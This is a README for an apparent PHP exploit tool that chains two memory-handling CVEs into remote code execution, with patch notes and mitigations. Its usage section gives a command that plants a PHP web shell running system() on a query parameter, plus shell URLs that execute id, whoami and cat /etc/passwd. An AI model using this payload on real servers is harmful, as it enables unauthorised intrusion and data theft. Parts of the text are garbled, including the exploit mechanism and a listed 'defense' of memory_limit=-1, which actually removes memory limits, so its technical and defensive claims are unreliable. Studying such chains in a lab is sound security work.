# php2shell

## Purpose
The purpose of this project is to show how 2 PHP vulnerabilities can combine under specific conditions and allow for remote code execution.

## How it works
This exploit is possible because of 2 CVEs that on there own are not of too much importance but under specific conditions they can be used for remote code execution from php 5.4 to 8.5.

- CVE-2026-109618 (out-of-memory cleanup): If the program hits an out-of-memory error, the interrupted data can be treated as valid and inserted into the program as if it was.

- CVE-2026-109619 (stale global state): Even if the memory is freed, a request and the internal state tied to it is not always removed unless during a normal reset. This means a later request using the same worker can reuse the leftover state.

How this exploit combines them first requires all the apache helps to be held to the heap of one can be manipulated. Once all of apache's workers are held the attacher sends a payload that fills the memory and triggers a out of memory condition. When this happens a pointer is bound to some data when it was supposed to be freed. Later on if the memory is reallocated the pointer that was supposed to be freed still holds its data which results in php running the payload.

## Defense/Preventative measures
There was a patch rolled out for the language on October 21st, 2026. This includes fixes for the two found vulnerabilities. The following information was found via the official [PHP webpage](https://www.php.net/archive/2026.php#2026-10-21-5) and github ([CVE-2026-109618](https://github.com/php/php-src/security/advisories/GHSA-w8hw-w9fx-j79w), [CVE-2026-109619](https://github.com/php/php-src/security/advisories/GHSA-6wmf-4rv5-p3rp)).

\- **CVE-2026-109618 (out-of-memory cleanup):** To avoid unsafe, early out of context exits, the variable longjmp() was removed and instead replaced with a “...graceful soft OOM triggered at the next VM safe point, and an immediate hard OOM using \_exit() if memory consumption reaches a second, higher threshold.” This patch means that during the shutdown procedure during an out-of-memory event, there will no longer be an invalid event and “PHP's normal ability to limit memory consumption is retained.” 

Another defense that was suggested included: 

&#x20;  \* Enforcing an administration level memory\_limit=-1

&#x20;  \* Keeping post\_max\_size conservative

&#x20;  \* Independently enforcing the decoded request size through the frontend

&#x20;  \* Reducing max\_input\_nesting\_level

&#x20;  \* Binding the number of inputs (including input variables, multipart parts, and headers within those parts and uploads). 

This would all mitigate any issues regarding out-of-memory loopholes and shutdowns, although it has been noted that this is not a full-proof solution, merely a weak defense.

&#x20;  \* **CVE-2026-109619 (stale global state):** Because the error lies within the session lifecycle, the proposed defenses stem back to interrupting or breaking the links within it. This included:

&#x20;  \* Removing fatal errors on any reachable or accessible paths to an attacker.

&#x20;  \* Removing warnings and diagnostics received after the normal request error state is cleared and all INI configuration that is applied before initializing requests.

&#x20;  \* Limiting the number of execution requests per worker.

These defenses aim to remove any idle or lingering information that could be changed to include malicious information or bits of code that may have been inserted into the heap to take advantage of the use-after-free, memory disclosure, or web worker’s privileges.


## Usage

Requires `python3`.

```bash
docker compose up --build -d

python3 php2shell/tools/php2shell_auto.py -u http://127.0.0.1:8080 \
  -c "printf '<?php system(\$_GET[\"c\"]); ?>' > /var/www/html/shell.php; id"
```

This prints a php file to `/shell.php` that receives a command via the `c` query param and executes it in a shell!

Once the exploit command prints:

```text
╭─ RESULT ─────────────────────────────────────────────────────────╮
│ PRE-AUTH RCE CONFIRMED                                           │
│ uid=33(www-data) gid=33(www-data) groups=33(www-data)            │
╰──────────────────────────────────────────────────────────────────╯
```

You can visit any of these and see the output of the command in the HTML:

<http://127.0.0.1:8080/shell.php?c=id>
<http://127.0.0.1:8080/shell.php?c=whoami>
<http://127.0.0.1:8080/shell.php?c=cat+/etc/passwd>

You can also replace any of those commands with your own command. If it's in the Docker container and it exits, you'll see what it printed to `stdout`.



## Conclusion 
Major Findings: Out-of-memory errors and heap injection are very easy ways to corrupt data, insert malicious code, or even just access private information. Vulnerabilities such as these can also stay hidden or quiet for a long time. It is easy to overlook and not always the first thing an attacker will try, even if it is relatively simple, solely because many programs and webpages have protections against them. They are also relatively easy to defend against using conservative memory allocation, protection against hidden memory objects or files, and proper clearing or cleaning of information during and after a session.

